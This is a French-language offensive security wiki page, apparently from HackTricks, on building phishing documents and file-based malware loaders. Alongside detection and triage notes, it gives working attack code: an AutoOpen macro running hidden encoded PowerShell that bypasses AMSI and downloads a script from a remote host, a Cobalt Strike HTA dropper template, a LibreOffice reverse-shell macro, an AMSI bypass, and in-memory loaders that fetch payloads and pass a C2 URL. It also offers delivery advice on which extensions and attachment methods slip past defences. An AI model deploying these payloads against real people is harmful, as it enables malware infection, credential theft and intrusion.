# <span class="translation-source-anchor" id="phishing-files--documents"></span>Fichiers et documents d’hameçonnage

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="office-documents"></span>Documents Office

Microsoft Word valide les données d’un fichier avant de l’ouvrir. Cette validation s’effectue en identifiant la structure des données conformément à la norme OfficeOpenXML. Si une erreur survient lors de l’identification de la structure des données, le fichier analysé ne sera pas ouvert.

En général, les fichiers Word contenant des macros utilisent l’extension `.docm`. Cependant, il est possible de renommer le fichier en modifiant son extension tout en conservant la possibilité d’exécuter ses macros.\
Par exemple, un fichier RTF ne prend pas en charge les macros par conception, mais un fichier DOCM renommé en RTF sera traité par Microsoft Word et pourra exécuter des macros.\
Les mêmes mécanismes et fonctionnalités s’appliquent à tous les logiciels de la suite Microsoft Office (Excel, PowerPoint, etc.).

Vous pouvez utiliser la commande suivante pour vérifier quelles extensions seront exécutées par certains programmes Office :

```bash
assoc | findstr /i "word excel powerp"
```

Les fichiers DOCX faisant référence à un modèle distant (Fichier – Options – Compléments – Gérer : Modèles – Atteindre) contenant des macros peuvent également « exécuter » des macros.

### <span class="translation-source-anchor" id="external-image-load"></span>Chargement d’images externes

Accédez à : _Insertion --> Quick Parts --> Champ_\
_**Catégories** : Liens et références, **Noms de champ** : includePicture, et **Nom de fichier ou URL** :_ http://<ip>/whatever

![Documents Office - Chargement d’images externes : Accédez à : Insertion -- Quick Parts -- Champ](<../../images/image (155).png>)

Pour analyser un document reçu plutôt que d’en créer un, consultez [Analyse des macros VBA : code inutile et UserForms](../basic-forensic-methodology/specific-software-file-type-tricks/office-file-analysis.md#vba-macro-analysis-junk-code-and-userforms).

### <span class="translation-source-anchor" id="macros-backdoor"></span>Porte dérobée par macro

Il est possible d’utiliser des macros pour exécuter du code arbitraire à partir du document.

#### <span class="translation-source-anchor" id="autoload-functions"></span>Fonctions de chargement automatique

Plus elles sont courantes, plus il est probable que l’antivirus les détecte.

- AutoOpen()
- Document_Open()

#### <span class="translation-source-anchor" id="macros-code-examples"></span>Exemples de code de macros

```vba
Sub AutoOpen()
    CreateObject("WScript.Shell").Exec ("powershell.exe -nop -Windowstyle hidden -ep bypass -enc JABhACAAPQAgACcAUwB5AHMAdABlAG0ALgBNAGEAbgBhAGcAZQBtAGUAbgB0AC4AQQB1AHQAbwBtAGEAdABpAG8AbgAuAEEAJwA7ACQAYgAgAD0AIAAnAG0AcwAnADsAJAB1ACAAPQAgACcAVQB0AGkAbABzACcACgAkAGEAcwBzAGUAbQBiAGwAeQAgAD0AIABbAFIAZQBmAF0ALgBBAHMAcwBlAG0AYgBsAHkALgBHAGUAdABUAHkAcABlACgAKAAnAHsAMAB9AHsAMQB9AGkAewAyAH0AJwAgAC0AZgAgACQAYQAsACQAYgAsACQAdQApACkAOwAKACQAZgBpAGUAbABkACAAPQAgACQAYQBzAHMAZQBtAGIAbAB5AC4ARwBlAHQARgBpAGUAbABkACgAKAAnAGEAewAwAH0AaQBJAG4AaQB0AEYAYQBpAGwAZQBkACcAIAAtAGYAIAAkAGIAKQAsACcATgBvAG4AUAB1AGIAbABpAGMALABTAHQAYQB0AGkAYwAnACkAOwAKACQAZgBpAGUAbABkAC4AUwBlAHQAVgBhAGwAdQBlACgAJABuAHUAbABsACwAJAB0AHIAdQBlACkAOwAKAEkARQBYACgATgBlAHcALQBPAGIAagBlAGMAdAAgAE4AZQB0AC4AVwBlAGIAQwBsAGkAZQBuAHQAKQAuAGQAbwB3AG4AbABvAGEAZABTAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADkAMgAuADEANgA4AC4AMQAwAC4AMQAxAC8AaQBwAHMALgBwAHMAMQAnACkACgA=")
End Sub
```

```vba
Sub AutoOpen()

  Dim Shell As Object
  Set Shell = CreateObject("wscript.shell")
  Shell.Run "calc"

End Sub
```

```vba
Dim author As String
author = oWB.BuiltinDocumentProperties("Author")
With objWshell1.Exec("powershell.exe -nop -Windowsstyle hidden -Command-")
 .StdIn.WriteLine author
 .StdIn.WriteBlackLines 1
```

```vba
Dim proc As Object
Set proc = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
proc.Create "powershell <beacon line generated>
```

#### <span class="translation-source-anchor" id="excel-workbook_open-with-payload-fragments-in-cells"></span>Excel `Workbook_Open` avec des fragments de charge utile dans les cellules

Une macro `.xlsm` peut conserver un exécutable encodé dans les cellules d’une feuille de calcul plutôt que dans le code source VBA. Dans l’exemple rapporté, `Workbook_Open` appelle une routine qui concatène le contenu Base64 à partir de `Sheets("Sheet 1").Range("D11")` vers le bas jusqu’à une cellule vide, le décode, l’écrit sous `%ProgramData%`, puis le lance. La macro doit être activée ou autorisée à s’exécuter automatiquement ; l’extrait montre uniquement la reconstitution à partir des cellules, et non les fonctions auxiliaires de décodage et d’écriture de fichier.<sup>[[17]](#references)[[18]](#references)</sup>

```vba
Set payload_range = Sheets("Sheet 1").Range("D11")
Do While payload_range.Value <> ""
    base64_payload = base64_payload & payload_range.Value
    Set payload_range = payload_range.Offset(1, 0)
Loop
```

La routine signalée écrit le fichier et le lance uniquement lorsque `Dir(payload) = ""`. Si ce chemin existe déjà, elle ignore ces deux actions lors des ouvertures suivantes.<sup>[[17]](#references)</sup>

#### <span class="translation-source-anchor" id="manually-remove-metadata"></span>Supprimer manuellement les métadonnées

Accédez à **Fichier > Informations > Inspecter le document > Inspecter le document** pour ouvrir l’Inspecteur de document. Cliquez sur **Inspecter** , puis sur **Tout supprimer** à côté de **Propriétés du document et informations personnelles**.

#### <span class="translation-source-anchor" id="doc-extension"></span>Extension DOC

Une fois terminé, sélectionnez le menu déroulant **Type de fichier** , puis remplacez le format **`.docx`** par **Word 97-2003 `.doc`**.\
Faites cela, car vous **ne pouvez pas enregistrer de macros dans un `.docx`** et que l’extension à macros **`.docm`** est **mal vue** **** (par exemple, l’icône de vignette affiche un énorme `!` et certaines passerelles Web/de messagerie les bloquent complètement). Par conséquent, l’extension **ancienne `.doc` est le meilleur compromis**.

#### <span class="translation-source-anchor" id="malicious-macros-generators"></span>Générateurs de macros malveillantes

- macOS
  - [**macphish**](https://github.com/cldrn/macphish)
  - [**Générateur de macros Mythic**](https://github.com/cedowens/Mythic-Macro-Generator)

## <span class="translation-source-anchor" id="libreoffice-odt-auto-run-macros-basic"></span>Macros à exécution automatique de LibreOffice ODT (Basic)

Les documents LibreOffice Writer peuvent intégrer des macros Basic et les exécuter automatiquement à l’ouverture du fichier en liant la macro à l’événement **Ouvrir le document** (Outils → Personnaliser → Événements → Ouvrir le document → Macro…).<sup>[[1]](#references)</sup> Une simple macro de shell inversé ressemble à ceci :

```vb
Sub Shell
    Shell("cmd /c powershell -enc BASE64_PAYLOAD"""")
End Sub
```

Notez les guillemets doublés (`""`) dans la chaîne : LibreOffice Basic les utilise pour échapper les guillemets littéraux. Les charges utiles se terminant par `...==""")` maintiennent ainsi l’équilibre entre la commande interne et l’argument Shell.

Conseils de distribution :

- Enregistrez le fichier au format `.odt` et liez la macro à l’événement du document pour qu’elle s’exécute immédiatement à son ouverture.
- Pour envoyer un e-mail avec `swaks`, utilisez `--attach @resume.odt` (le `@` est nécessaire pour envoyer les octets du fichier, et non la chaîne de son nom, en pièce jointe). C’est essentiel lorsqu’on exploite des serveurs SMTP qui acceptent des destinataires `RCPT TO` arbitraires sans validation.

## <span class="translation-source-anchor" id="hta-files"></span>Fichiers HTA

Un HTA est un programme Windows qui **combine HTML et langages de script (tels que VBScript et JScript)**. Il génère l’interface utilisateur et s’exécute en tant qu’application « entièrement approuvée », sans les contraintes du modèle de sécurité d’un navigateur.

Un HTA s’exécute à l’aide de **`mshta.exe`**, généralement **installé** avec **Internet Explorer**, ce qui rend **`mshta` dépendant d’IE**. Par conséquent, si Internet Explorer a été désinstallé, les HTA ne pourront pas s’exécuter.

```html
<--! Basic HTA Execution -->
<html>
  <head>
    <title>Hello World</title>
  </head>
  <body>
    <h2>Hello World</h2>
    <p>This is an HTA...</p>
  </body>

  <script language="VBScript">
    Function Pwn()
      Set shell = CreateObject("wscript.Shell")
      shell.run "calc"
    End Function

    Pwn
  </script>
</html>
```

```html
<--! Cobal Strike generated HTA without shellcode -->
<script language="VBScript">
  Function var_func()
  	var_shellcode = "<shellcode>"

  	Dim var_obj
  	Set var_obj = CreateObject("Scripting.FileSystemObject")
  	Dim var_stream
  	Dim var_tempdir
  	Dim var_tempexe
  	Dim var_basedir
  	Set var_tempdir = var_obj.GetSpecialFolder(2)
  	var_basedir = var_tempdir & "\" & var_obj.GetTempName()
  	var_obj.CreateFolder(var_basedir)
  	var_tempexe = var_basedir & "\" & "evil.exe"
  	Set var_stream = var_obj.CreateTextFile(var_tempexe, true , false)
  	For i = 1 to Len(var_shellcode) Step 2
  	    var_stream.Write Chr(CLng("&H" & Mid(var_shellcode,i,2)))
  	Next
  	var_stream.Close
  	Dim var_shell
  	Set var_shell = CreateObject("Wscript.Shell")
  	var_shell.run var_tempexe, 0, true
  	var_obj.DeleteFile(var_tempexe)
  	var_obj.DeleteFolder(var_basedir)
  End Function

  var_func
  self.close
</script>
```

## <span class="translation-source-anchor" id="fake-attachment-cards-in-html-email"></span>Fausses cartes de pièces jointes dans les e-mails HTML

Un e-mail HTML peut imiter la carte d’aperçu native des pièces jointes d’un fournisseur, plutôt que de contenir une véritable pièce jointe. Talos a observé une carte Gmail reconstituée à partir de quatre parties MIME PNG intégrées et encodées en Base64. L’ensemble de l’élément visuel interactif était contenu dans une seule ancre, et une valeur de destinataire dans `?m=<target-id>` permettait le suivi individuel des destinataires. Le lien commençait par `//` plutôt que par `http://` ou `https://` ; les navigateurs résolvent cette forme relative au protocole, mais les extracteurs d’URL qui ne détectent que les URL entièrement qualifiées peuvent ne pas la repérer.<sup>[[11]](#references)</sup>

Lors de l’analyse, examinez le MIME brut au lieu de vous fier à la liste des pièces jointes affichée. Reconstituez la façon dont les parties image intégrées forment la carte visuelle, repérez l’ancre qui l’enveloppe et normalisez les valeurs `href` relatives au protocole avant d’extraire les URL.<sup>[[11]](#references)</sup>

Pour les tests d’usurpation de l’expéditeur dans l’enveloppe/les en-têtes et d’alignement DMARC, consultez [Contre-mesures contre l’usurpation de courrier SMTP](../../network-services-pentesting/pentesting-smtp/index.html#spf-pass-with-an-unaligned-visible-sender).

## <span class="translation-source-anchor" id="forcing-ntlm-authentication"></span>Forcer l’authentification NTLM

Il existe plusieurs façons de **« forcer à distance » l’authentification NTLM** ; par exemple, vous pouvez ajouter des **images invisibles** aux e-mails ou au code HTML auquel l’utilisateur accédera (même via une attaque MitM HTTP ?). Vous pouvez aussi envoyer à la victime **l’adresse de fichiers** qui **déclencheront** une **authentification** dès la **simple ouverture du dossier.**

**Découvrez ces pistes et d’autres encore dans les pages suivantes :**


{{#ref}}
../../windows-hardening/active-directory-methodology/printers-spooler-service-abuse.md
{{#endref}}


{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Relais NTLM

N’oubliez pas qu’il est possible non seulement de voler le hachage ou les données d’authentification, mais aussi de **mener des attaques par relais NTLM** :

- [**Attaques par relais NTLM**](../pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#ntlm-relay-attack)
- [**AD CS ESC8 (relais NTLM vers des certificats)**](../../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8)

## <span class="translation-source-anchor" id="lnk-to-ftpexe-local-command-staging"></span>Raccourci LNK vers `ftp.exe` pour exécuter des commandes locales

Un raccourci peut lancer `ftp.exe -s:icon.ico` avec un fichier texte de commandes déguisé sous une extension d’image.<sup>[[12]](#references)</sup> L’option `-s:` lit les commandes FTP locales ; sous Windows 8 et les versions ultérieures, ce fichier doit être encodé en UTF-8.<sup>[[13]](#references)</sup> Une ligne commençant par `!` exécute une commande locale via `cmd /c`, sans envoyer cette commande à un serveur FTP. Aucune connexion FTP n’est nécessaire pour cette exécution locale.<sup>[[14]](#references)</sup> Dans la chaîne rapportée, le script FTP accédait à un deuxième fichier de commandes. La ligne `!` complète est importante : `!more res.ico` seul affiche le fichier, tandis qu’un tube vers `cmd` en exécute le contenu.<sup>[[12]](#references)[[14]](#references)</sup>

La même chaîne utilisait une tâche récurrente pour relire un fichier de commandes modifiable, plutôt que d’installer un nouvel exécutable à chaque mise à jour. L’action de la tâche était `conhost --headless cmd /c more C:\Users\Public\Music\err.log|cmd` ; le fichier contenait une commande qui récupérait des instructions à son exécution. Une variante connexe téléchargeait un fichier de commandes de remplacement avant l’exécution planifiée. Le fichier doit être présent et lisible au déclenchement de la tâche ; `conhost` n’élève pas les privilèges de la tâche au-delà du jeton utilisateur configuré.<sup>[[12]](#references)</sup> Consultez [l’exécution des tâches planifiées](../../windows-hardening/lateral-movement/atexec.md) pour en savoir plus sur leur fonctionnement.

## <span class="translation-source-anchor" id="vhdx-shortcut-with-hidden-msi-and-decoy-document"></span>Raccourci VHDX avec MSI masqué et document leurre

Un VHDX monté peut afficher un raccourci LNK tout en dissimulant un MSI et un tableur leurre sur le même volume. Dans la chaîne rapportée, le LNK utilisait `cmd.exe /c Visa_Details.msi & Attachment-2.xls`. Le séparateur `&` ouvre le leurre même si la commande du programme d’installation échoue ; l’ouverture du document ne prouve pas que l’installation a réussi. Il s’agit d’une variante de livraison de [l’exécution d’une action personnalisée MSI](../../windows-hardening/windows-local-privilege-escalation/create-msi-with-wix.md), et non, à elle seule, d’une élévation de privilèges via MSI.<sup>[[12]](#references)</sup>

Pour ce MSI, `CustomAction.Type` **194** combine un EXE stocké dans la table `Binary` (**2**), l’ignorance du code de retour (**64**) et l’exécution asynchrone (**128**). La combinaison **64 + 128** signifie que Windows Installer n’attend pas la fin de l’EXE ; le seul indicateur 128 ferait attendre la fin de la séquence.<sup>[[15]](#references)[[16]](#references)</sup> Vérifiez la valeur `Source` de l’action par rapport à la table `Binary`, ainsi que son emplacement dans `InstallExecuteSequence`, avant d’attribuer l’exécution à cet EXE intégré.<sup>[[12]](#references)[[15]](#references)</sup> Un [chemin UNC WebDAV peut servir à distribuer un MSI distant](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-msi-from-a-webdav-unc-path), mais il s’agit d’un point d’entrée différent.

## <span class="translation-source-anchor" id="lnk-loaders--zip-embedded-payloads-fileless-chain"></span>Chargeurs LNK + charges utiles intégrées dans un ZIP (chaîne sans fichier)

Des campagnes très efficaces distribuent un ZIP contenant deux documents leurres légitimes (PDF/DOCX) et un fichier .lnk malveillant. L’astuce consiste à stocker le chargeur PowerShell proprement dit dans les octets bruts du ZIP, après un marqueur unique ; le fichier .lnk l’extrait et l’exécute entièrement en mémoire.<sup>[[2]](#references)</sup>

Flux typique mis en œuvre par la commande PowerShell en une ligne du fichier .lnk :

1) Rechercher le ZIP d’origine dans les emplacements courants : Bureau, Téléchargements, Documents, %TEMP%, %ProgramData% et dossier parent du répertoire de travail actuel.
2) Lire les octets du ZIP et rechercher un marqueur codé en dur (par exemple, xFIQCV). Tout ce qui suit le marqueur constitue la charge utile PowerShell intégrée.
3) Copier le ZIP dans %ProgramData%, l’extraire à cet endroit et ouvrir le leurre .docx pour paraître légitime.
4) Contourner AMSI pour le processus actuel : `[System.Management.Automation.AmsiUtils]::amsiInitFailed = $true`
5) Désobfusquer l’étape suivante (par exemple, supprimer tous les caractères #) et l’exécuter en mémoire.

Exemple de squelette PowerShell pour extraire et exécuter l’étape intégrée :

```powershell
$marker   = [Text.Encoding]::ASCII.GetBytes('xFIQCV')
$paths    = @(
  "$env:USERPROFILE\Desktop", "$env:USERPROFILE\Downloads", "$env:USERPROFILE\Documents",
  "$env:TEMP", "$env:ProgramData", (Get-Location).Path, (Get-Item '..').FullName
)
$zip = Get-ChildItem -Path $paths -Filter *.zip -ErrorAction SilentlyContinue -Recurse | Sort-Object LastWriteTime -Descending | Select-Object -First 1
if(-not $zip){ return }
$bytes = [IO.File]::ReadAllBytes($zip.FullName)
$idx   = [System.MemoryExtensions]::IndexOf($bytes, $marker)
if($idx -lt 0){ return }
$stage = $bytes[($idx + $marker.Length) .. ($bytes.Length-1)]
$code  = [Text.Encoding]::UTF8.GetString($stage) -replace '#',''
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
Invoke-Expression $code
```

Remarques
- La distribution exploite souvent des sous-domaines PaaS réputés (par exemple, *.herokuapp.com) et peut filtrer les charges utiles (servir des ZIP inoffensifs selon l’adresse IP/l’agent utilisateur).
- L’étape suivante déchiffre souvent du shellcode encodé en base64/XOR et l’exécute via Reflection.Emit + VirtualAlloc afin de réduire au minimum les traces sur disque.

Persistance utilisée dans la même chaîne
- Détournement de COM TypeLib du contrôle Microsoft Web Browser afin qu’IE/Explorer ou toute application l’intégrant relance automatiquement la charge utile.<sup>[[2]](#references)[[4]](#references)</sup> Voir les détails et les commandes prêtes à l’emploi ici :

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/com-hijacking.md
{{#endref}}

Hunting/IOCs
- Fichiers ZIP contenant la chaîne ASCII du marqueur (par exemple, xFIQCV) ajoutée aux données de l’archive.
- Fichier .lnk qui parcourt les dossiers parents et utilisateur pour localiser le ZIP et ouvre un document leurre.
- Altération d’AMSI via `[System.Management.Automation.AmsiUtils]::amsiInitFailed`.
- Longs échanges professionnels se terminant par des liens hébergés sous des domaines PaaS de confiance.

## <span class="translation-source-anchor" id="lnk-decoy-first-staging--scheduled-task-persistence--trusted-cpl-side-loading"></span>Leurre LNK d’abord → persistance par tâche planifiée → chargement latéral d’un CPL de confiance

Un autre schéma récurrent est un **fichier `.lnk` se faisant passer pour un document** qui ouvre immédiatement un leurre inoffensif tout en préparant la véritable chaîne en arrière-plan.<sup>[[3]](#references)</sup>

Flux observé :
1. Le raccourci **se fait passer pour un PDF** et utilise `conhost.exe` ou un proxy similaire pour lancer un téléchargeur PowerShell obfusqué.
2. PowerShell fragmente les jetons évidents (`iw''r`, `g''c''i`, `r''e''n`, `c''p''i`, `&(g''cm sch*)`), de sorte que les détections naïves recherchant `iwr`, `gci`, `ren`, `cpi` ou `schtasks` ne repèrent pas la commande.
3. Le programme d’installation télécharge d’abord le **document leurre**, l’ouvre pour la victime, puis reconstitue les fichiers malveillants en arrière-plan.
4. Les charges utiles peuvent être écrites avec des **extensions factices** , puis renommées en supprimant des caractères de remplissage, ce qui retarde l’apparition d’artefacts évidents tels que `.exe` / `.cpl`.
5. La persistance est assurée par une **tâche planifiée déclenchée chaque minute** qui lance un binaire hôte de confiance depuis un chemin accessible en écriture par l’utilisateur.

Quelques indices de détection utiles correspondant à ce schéma :

```powershell
# Suspicious split-token PowerShell seen in LNK chains
iw''r
r''e''n
&(g''cm sch*) /create /Sc minute /tn GoogleErrorReport /tr "$env:PUBLIC\Fondue"
```

Voici une structure de dépôt temporaire utile à reconnaître :
- `C:\Users\Public\<decoy>.pdf`
- `C:\Users\Public\<trusted>.exe`
- `C:\Users\Public\<malicious>.cpl` ou `.dll`
- `C:\Windows\Tasks\<blob>.dat`

### <span class="translation-source-anchor" id="why-the-second-stage-is-stealthy"></span>Pourquoi la deuxième étape est furtive

Dans l’étude de cas de Rapid7, la tâche planifiée lançait à plusieurs reprises **`Fondue.exe`** depuis `C:\Users\Public\`. Comme **`APPWIZ.cpl`** avait été placé à côté et exportait **`RunFODW`**, le binaire Microsoft de confiance a chargé le CPL de l’attaquant à la place de la copie système légitime.

Le CPL effectue ensuite les opérations suivantes :
- Lit un bloc **AES-256-CBC** depuis `C:\Windows\Tasks\editor.dat`
- Le déchiffre à l’aide de **Windows CNG / `bcrypt.dll`**
- Alloue de la mémoire exécutable et y copie le shellcode déchiffré
- L’exécute indirectement en passant le pointeur vers le shellcode en tant que fonction de rappel pour **`EnumUILanguagesW`**

Cette dernière étape mérite une détection distincte : les malwares évitent souvent un saut direct de type `((void(*)())buf)()` et détournent plutôt une **fonction WinAPI légitime qui accepte une fonction de rappel** pour transférer l’exécution.

La charge utile déchiffrée dans cette campagne était un shellcode **Donut** , qui a ensuite mappé le PE final entièrement en mémoire et neutralisé **AMSI/WLDP/ETW** dans le processus courant avant de céder l’exécution. Pour en savoir plus sur le chargement latéral et le post-traitement en mémoire, consultez :

{{#ref}}
../../windows-hardening/windows-local-privilege-escalation/dll-hijacking/README.md
{{#endref}}

{{#ref}}
../../windows-hardening/av-bypass.md
{{#endref}}

Pistes de détection concrètes :
- Un `.lnk` qui lance `powershell.exe` ou `conhost.exe`, puis affiche un document leurre.
- Des téléchargements éphémères dans **`C:\Users\Public\`** , suivis du renommage immédiat de fichiers portant des extensions fantaisistes.
- Des tâches planifiées aux noms anodins, tels que `GoogleErrorReport`, exécutées depuis des **répertoires accessibles en écriture par l’utilisateur**.
- Des binaires de confiance qui chargent des fichiers **`.cpl` / `.dll`** depuis le même répertoire non système.
- Des blocs de texte Base64 écrits sous **`C:\Windows\Tasks\`** , puis lus par le module chargé latéralement.

Pour le chargement direct d’applets à distance au lieu du chargement latéral local de CPL, consultez [Applets du Panneau de configuration via WebDAV](../../network-services-pentesting/pentesting-web/put-method-webdav.md#remote-control-panel-applets-over-webdav).

## <span class="translation-source-anchor" id="steganography-delimited-payloads-in-images-powershell-stager"></span>Charges utiles délimitées par stéganographie dans des images (script PowerShell de premier étage)

Les chaînes de chargement récentes distribuent un JavaScript/VBS obfusqué qui décode et exécute un script PowerShell de premier étage encodé en Base64. Ce script télécharge une image (souvent un GIF) contenant une DLL .NET encodée en Base64 et dissimulée sous forme de texte brut entre des marqueurs de début et de fin uniques. Le script recherche ces délimiteurs (exemples observés sur le terrain : «<<sudo_png>> … <<sudo_odt>>>»), extrait le texte situé entre eux, le décode de Base64 en octets, charge l’assembly en mémoire et appelle une méthode d’entrée connue avec l’URL C2.<sup>[[5]](#references)</sup>

Flux de travail
- Étape 1 : dropper JS/VBS dans une archive → décode le Base64 intégré → lance un stager PowerShell avec -nop -w hidden -ep bypass.
- Étape 2 : le stager PowerShell → télécharge une image, extrait le Base64 délimité par des marqueurs, charge la DLL .NET en mémoire et appelle sa méthode (par ex. VAI) en lui transmettant l’URL C2 et des options.
- Étape 3 : le chargeur récupère la charge utile finale et l’injecte généralement par hollowing de processus dans un binaire de confiance (souvent MSBuild.exe).<sup>[[7]](#references)[[8]](#references)</sup> Pour en savoir plus sur le hollowing de processus et l’exécution par proxy via des utilitaires de confiance, consultez :

{{#ref}}
../../reversing/common-api-used-in-malware.md
{{#endref}}

Exemple PowerShell pour extraire une DLL d’une image et appeler une méthode .NET en mémoire :

<details>
<summary>Extracteur et chargeur PowerShell de charges utiles stéganographiques</summary>

```powershell
# Download the carrier image and extract a Base64 DLL between custom markers, then load and invoke it in-memory
param(
  [string]$Url    = 'https://example.com/payload.gif',
  [string]$StartM = '<<sudo_png>>',
  [string]$EndM   = '<<sudo_odt>>',
  [string]$EntryType = 'Loader',
  [string]$EntryMeth = 'VAI',
  [string]$C2    = 'https://c2.example/payload'
)
$img = (New-Object Net.WebClient).DownloadString($Url)
$start = $img.IndexOf($StartM)
$end   = $img.IndexOf($EndM)
if($start -lt 0 -or $end -lt 0 -or $end -le $start){ throw 'markers not found' }
$b64 = $img.Substring($start + $StartM.Length, $end - ($start + $StartM.Length))
$bytes = [Convert]::FromBase64String($b64)
$asm = [Reflection.Assembly]::Load($bytes)
$type = $asm.GetType($EntryType)
$method = $type.GetMethod($EntryMeth, [Reflection.BindingFlags] 'Public,Static,NonPublic')
$null = $method.Invoke($null, @($C2, $env:PROCESSOR_ARCHITECTURE))
```

</details>

Remarques
- Il s’agit de ATT&CK T1027.003 (stéganographie/masquage par marqueurs).<sup>[[6]](#references)</sup> Les marqueurs varient selon les campagnes.
- Le contournement d’AMSI/ETW et la désobfuscation des chaînes sont généralement effectués avant le chargement de l’assembly.
- Recherche de menaces : analyser les images téléchargées à la recherche de délimiteurs connus ; repérer les accès de PowerShell aux images suivis immédiatement du décodage de blocs Base64.

Voir aussi les outils de stéganographie et les techniques d’extraction :

{{#ref}}
../../stego/workflow/README.md#quick-triage-checklist
{{#endref}}

## <span class="translation-source-anchor" id="jsvbs-droppers--base64-powershell-staging"></span>Droppers JS/VBS → préparation de PowerShell en Base64

Une première étape récurrente consiste en un petit fichier `.js` ou `.vbs` fortement obfusqué, livré dans une archive. Son seul objectif est de décoder une chaîne Base64 intégrée et de lancer PowerShell avec `-nop -w hidden -ep bypass` afin d’amorcer l’étape suivante via HTTPS.<sup>[[5]](#references)</sup>

Logique schématique (abstraite) :
- Lire le contenu de son propre fichier
- Repérer un bloc Base64 entre des chaînes parasites
- Décoder en script PowerShell ASCII
- Exécuter avec `wscript.exe`/`cscript.exe` en appelant `powershell.exe`

Indices de détection
- Des pièces jointes JS/VBS archivées qui lancent `powershell.exe` avec `-enc`/`FromBase64String` dans la ligne de commande.
- `wscript.exe` lançant `powershell.exe -nop -w hidden` depuis des chemins temporaires utilisateur.

## <span class="translation-source-anchor" id="msc-documents-as-execution-containers-grimresource"></span>Documents MSC utilisés comme conteneurs d’exécution (GrimResource)

Les fichiers Microsoft Management Console (`.msc`) sont des définitions de console XML normalement ouvertes par `mmc.exe`. **GrimResource** exploite une référence `StringTable` vers une ressource `apds.dll` contenant une ancienne primitive XSS, de sorte que lorsqu’un utilisateur ouvre la console piégée, du JavaScript s’exécute dans `mmc.exe`. Les échantillons observés combinaient une obfuscation basée sur `transformNode` avec **DotNetToJScript** pour instancier une charge utile .NET sans passer par le chemin habituel des macros Office.<sup>[[9]](#references)</sup>

Pour le triage statique, traitez un fichier MSC non fiable comme du texte et ne le double-cliquez **pas** :<sup>[[9]](#references)</sup>

```bash
file lure.msc
xmllint --format lure.msc > lure.formatted.xml
grep -Eina 'apds\.dll|res://|StringTable|transformNode|ActiveXObject|FromBase64String' lure.formatted.xml
strings -el lure.msc | grep -Ei 'powershell|cmd\.exe|http|base64'
```

Parmi les pivots d’exécution les plus révélateurs, on trouve `mmc.exe` qui charge le CLR ou des composants de script, établit des connexions réseau ou lance `powershell.exe`, `cmd.exe`, `wscript.exe`, `cscript.exe`, `mshta.exe`, `rundll32.exe` ou un exécutable inattendu. Le format est légitime ; les détections doivent donc corréler **l’origine + un contenu XML/de script suspect + le comportement de `mmc.exe`** au lieu de bloquer tous les fichiers MSC.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="pdfqr-redirectors-and-payload-gating"></span>PDF et QR codes de redirection, et filtrage des charges utiles

Un PDF n’a pas besoin d’exploiter une vulnérabilité pour être utile. Des campagnes récentes placent un **QR code ou un lien ordinaire** dans un document à l’apparence anodine, détournent la session du navigateur des contrôles de messagerie et personnalisent la destination à l’aide de l’adresse du destinataire. Microsoft a documenté des PDF de 2025 dont les URL de QR code étaient uniques à chaque destinataire et menaient à une infrastructure de vol d’identifiants RaccoonO365 ; une chaîne parallèle utilisait le filtrage par IP et environnement pour renvoyer un parcours JavaScript/MSI aux visiteurs ciblés, mais un PDF inoffensif aux scanners ou aux clients non autorisés.<sup>[[10]](#references)</sup>

Examinez les actions associées au PDF ainsi que les QR codes rendus. Un QR code peut être dessiné sous forme vectorielle plutôt qu’enregistré comme image extractible ; rasterisez donc chaque page et extrayez également les images intégrées :

```bash
pdfid.py lure.pdf
pdfdetach -list lure.pdf
qpdf --qdf --object-streams=disable lure.pdf expanded.pdf
grep -aE '/(URI|OpenAction|AA|Launch|EmbeddedFile)|https?://' expanded.pdf
pdfimages -png lure.pdf image
pdftoppm -png -r 300 lure.pdf page
zbarimg --quiet image-*.png page-*.png
```

Inspectez les destinations décodées et les redirections depuis un système d’analyse isolé, sans vous authentifier. Parmi les caractéristiques utiles à la recherche, citons les PDF contenant uniquement un QR code et des corps de message presque vides, l’adresse e-mail du destinataire intégrée à un paramètre de requête, plusieurs redirections passant par des services d’hébergement réputés, et des contenus différents selon l’adresse IP, la géolocalisation, les cookies, le référent ou l’agent utilisateur. Comparez les requêtes à l’aide de profils contrôlés, car une seule récupération par bac à sable peut ne recevoir que le leurre.<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="windows-files-to-steal-ntlm-hashes"></span>Fichiers Windows permettant de voler des hachages NTLM

Consultez la page sur les **emplacements permettant de voler des identifiants NTLM** :

{{#ref}}
../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Références

- [1] [HTB Job – Macro LibreOffice → webshell IIS → GodPotato](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [2] [Check Point Research – Campagne ZipLine : une attaque d’hameçonnage sophistiquée ciblant des entreprises américaines](https://research.checkpoint.com/2025/zipline-phishing-campaign/)
- [3] [Rapid7 – Malware à la mode : suivi des techniques de Dropping Elephant à travers une chaîne de chargeurs sur le thème de la Chine](https://www.rapid7.com/blog/post/tr-malware-tracking-dropping-elephant-tradecraft-china-themed-loader-chain)
- [4] [Détourner la TypeLib – Nouvelle technique de persistance COM (CICADA8)](https://cicada-8.medium.com/hijack-the-typelib-new-com-persistence-technique-32ae1d284661)
- [5] [Unit 42 – Le chargeur PhantomVAI distribue toute une gamme de logiciels voleurs d’informations](https://unit42.paloaltonetworks.com/phantomvai-loader-delivers-infostealers/)
- [6] [MITRE ATT&CK – Stéganographie (T1027.003)](https://attack.mitre.org/techniques/T1027/003/)
- [7] [MITRE ATT&CK – Creusement de processus (T1055.012)](https://attack.mitre.org/techniques/T1055/012/)
- [8] [MITRE ATT&CK – Exécution par proxy via des utilitaires de développeur approuvés : MSBuild (T1127.001)](https://attack.mitre.org/techniques/T1127/001/)
